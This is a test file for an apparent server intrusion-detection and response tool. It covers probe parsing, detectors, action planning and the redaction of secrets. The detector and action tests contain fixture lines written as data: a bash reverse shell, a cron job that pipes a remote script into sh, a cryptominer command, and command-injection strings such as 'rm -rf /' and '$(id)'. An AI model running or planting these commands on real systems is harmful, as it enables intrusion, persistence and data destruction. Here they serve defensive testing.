import { describe, expect, it } from 'vitest';
import { execFileSync } from 'node:child_process';
import { serverSchema } from '../src/config.js';
import { buildProbe, parseProbe, type Snapshot } from '../src/collectors/probe.js';
import { detect } from '../src/detectors/index.js';
import { redact } from '../src/ai/index.js';
import { zodToJsonSchemaLite } from '../src/ai/schema.js';
import { AnalysisSchema } from '../src/ai/types.js';
import { plan } from '../src/actions/index.js';

const server = serverSchema.parse({
  id: 'web-1',
  name: 'Web 1',
  connector: { type: 'ssh', host: '203.0.113.5', user: 'redroom', privateKeyPath: '/dev/null' },
  deployments: [{ path: '/var/www/app', repo: 'backend' }],
  uploadDirs: ['/var/www/app/public/uploads'],
  adminCidrs: ['198.51.100.7/32'],
});

const SHA = 'a'.repeat(40);

function probeOutput(extra: Partial<Record<string, string[]>> = {}): string {
  const sections: Record<string, string[]> = {
    privileged: ['1'],
    meta: ['web-1|2026-12-01 10:00:00|2|0.30|6.8.0'],
    mem: ['41'],
    disk: ['/|55'],
    authfail: [],
    accepted: ['deploy|198.51.100.7|publickey|12'],
    keys: ['deploy|SHA256:' + 'A'.repeat(43) + '|deploy@laptop (ED25519)'],
    rootusers: ['root'],
    sudoers: ['deploy'],
    procs: ['812|www-data|3.0|1.2|5000|php-fpm8.3|php-fpm: pool www'],
    suspicious: [],
    listen: ['tcp|0.0.0.0:22|sshd', 'tcp|0.0.0.0:443|nginx'],
    outbound: [],
    cron: ['crontab:deploy|* * * * * cd /var/www/app && php artisan schedule:run'],
    deploy: [`/var/www/app|${SHA}|`],
    uploads: [],
    webshell: [],
    files: ['/etc/passwd|1111111111111111|644|root', '/etc/shadow|2222222222222222|640|root', '/etc/ssh/sshd_config|3333333333333333|644|root'],
    ...extra,
  };
  return Object.entries(sections).map(([k, v]) => `@@REDROOM ${k}\n${(v ?? []).join('\n')}`).join('\n') + '\n@@REDROOM end\n';
}

const baseline = parseProbe(probeOutput());
const run = (snap: Snapshot, b: Snapshot | null = baseline, inRepo: boolean | null = true) =>
  detect({ server, snapshot: snap, baseline: b, deployedCommitInRepo: { '/var/www/app': inRepo }, reachable: true });

describe('probe', () => {
  it('generates valid bash', () => {
    execFileSync('bash', ['-n'], { input: buildProbe(server) });
  });

  it('parses every section', () => {
    expect(baseline.privileged).toBe(true);
    expect(baseline.host.cpus).toBe(2);
    expect(baseline.keys[0]?.user).toBe('deploy');
    expect(baseline.deployments[0]).toEqual({ path: '/var/www/app', head: SHA, dirty: [] });
    expect(baseline.cron[0]?.source).toBe('crontab:deploy');
  });

  it('runs read-only on this machine and produces a parsable snapshot', () => {
    const out = execFileSync('bash', ['-s'], { input: buildProbe(server), encoding: 'utf8', timeout: 60000 });
    const s = parseProbe(out);
    expect(out).toContain('@@REDROOM end');
    expect(s.host.hostname.length).toBeGreaterThan(0);
  });
});

describe('detectors', () => {
  it('a clean scan equal to the baseline has no findings', () => {
    expect(run(baseline).filter((f) => f.severity !== 'info')).toEqual([]);
  });

  it('brute force that succeeded is critical', () => {
    const s = parseProbe(probeOutput({ authfail: ['45.13.2.9|340'], accepted: ['deploy|198.51.100.7|publickey|12', 'root|45.13.2.9|password|1'] }));
    const f = run(s);
    expect(f.find((x) => x.kind === 'brute-force')?.evidence.ip).toBe('45.13.2.9');
    expect(f.find((x) => x.kind === 'suspicious-login')?.severity).toBe('critical');
  });

  it('new root key, miner, reverse shell and download cron', () => {
    const s = parseProbe(probeOutput({
      keys: ['deploy|SHA256:' + 'A'.repeat(43) + '|deploy@laptop (ED25519)', 'root|SHA256:' + 'B'.repeat(43) + '|x@kali (RSA)'],
      suspicious: ['4242|www-data|/tmp/.x/xmrig -o stratum+tcp://pool.example:3333', '4343|www-data|bash -i >& /dev/tcp/45.13.2.9/4444 0>&1'],
      cron: ['crontab:www-data|*/5 * * * * curl -fsSL http://45.13.2.9/x.sh | sh'],
      outbound: ['10.0.0.5:51234|45.13.2.9:3333|xmrig'],
    }));
    const kinds = run(s).map((f) => `${f.kind}:${f.severity}`);
    expect(kinds).toContain('unauthorized-key:critical');
    expect(kinds).toContain('cryptominer:critical');
    expect(kinds).toContain('reverse-shell:critical');
    expect(kinds).toContain('persistence:critical');
    expect(kinds).toContain('c2-traffic:high');
  });

  it('changed PHP on the server is critical tampering; storage/ is ignored', () => {
    const s = parseProbe(probeOutput({ deploy: [`/var/www/app|${SHA}| M public/index.php; M storage/logs/laravel.log;`] }));
    const t = run(s).find((f) => f.kind === 'code-tampering');
    expect(t?.severity).toBe('critical');
    expect(String(t?.evidence.files)).toBe('public/index.php');
  });

  it('commit unknown to the repo is flagged', () => {
    expect(run(baseline, baseline, false).some((f) => f.fingerprint.startsWith('tamper:unknown-commit'))).toBe(true);
  });

  it('script in uploads and web shell patterns', () => {
    const s = parseProbe(probeOutput({ uploads: ['/var/www/app/public/uploads/2026/12/avatar.php'], webshell: ['/var/www/app/app/Http/x.php'] }));
    expect(run(s).filter((f) => f.kind === 'web-shell')).toHaveLength(2);
  });

  it('unreachable server is an outage', () => {
    const f = detect({ server, snapshot: baseline, baseline, deployedCommitInRepo: {}, reachable: false, unreachableReason: 'timeout' });
    expect(f).toHaveLength(1);
    expect(f[0]?.kind).toBe('outage');
  });
});

describe('actions', () => {
  const ctx = { server, connector: { exec: async () => ({ code: 0, stdout: '', stderr: '' }), close: async () => undefined }, isolation: null, knownGood: { '/var/www/app': [SHA] }, commitInRepo: async () => true };

  it('rejects injection in parameters', async () => {
    await expect(plan('block-ip', { ip: '1.2.3.4; rm -rf /' }, ctx)).rejects.toThrow(/invalid/);
    await expect(plan('remove-ssh-key', { user: 'root', fingerprint: 'SHA256:x$(id)' }, ctx)).rejects.toThrow(/invalid/);
    await expect(plan('rollback', { path: '/var/www/app', commit: 'HEAD~1' }, ctx)).rejects.toThrow(/invalid/);
  });

  it('refuses to block an admin address', async () => {
    await expect(plan('block-ip', { ip: '198.51.100.7/32' }, ctx)).rejects.toThrow(/admin/);
  });

  it('refuses rollback to a commit that is not in the repo', async () => {
    await expect(plan('rollback', { path: '/var/www/app', commit: 'b'.repeat(40) }, { ...ctx, commitInRepo: async () => false })).rejects.toThrow(/not on/);
  });

  it('warns when rolling back to a commit never seen clean', async () => {
    const p = await plan('rollback', { path: '/var/www/app', commit: 'c'.repeat(40) }, ctx);
    expect(p.warnings.join(' ')).toMatch(/never seen running/);
  });
});

describe('AI payload', () => {
  it('redacts secrets before anything leaves', () => {
    const out = redact(
      { a: 'DB_PASSWORD=hunter2 and AKIAABCDEFGHIJKLMNOP', b: ['https://user:pa55@git.example.com/x.git', 'token: sk-ant-abcdefghijklmnopqrstu'], ip: '45.13.2.9' },
      { ips: true },
    );
    const s = JSON.stringify(out);
    expect(s).not.toContain('hunter2');
    expect(s).not.toContain('AKIAABCDEFGHIJKLMNOP');
    expect(s).not.toContain('pa55');
    expect(s).not.toContain('sk-ant-abcdefghijklmnopqrstu');
    expect(s).toContain('45.13.x.x');
  });

  it('JSON schema is strict-mode friendly', () => {
    const j = zodToJsonSchemaLite(AnalysisSchema) as { additionalProperties: boolean; required: string[] };
    expect(j.additionalProperties).toBe(false);
    expect(j.required).toContain('recommendedActions');
  });
});
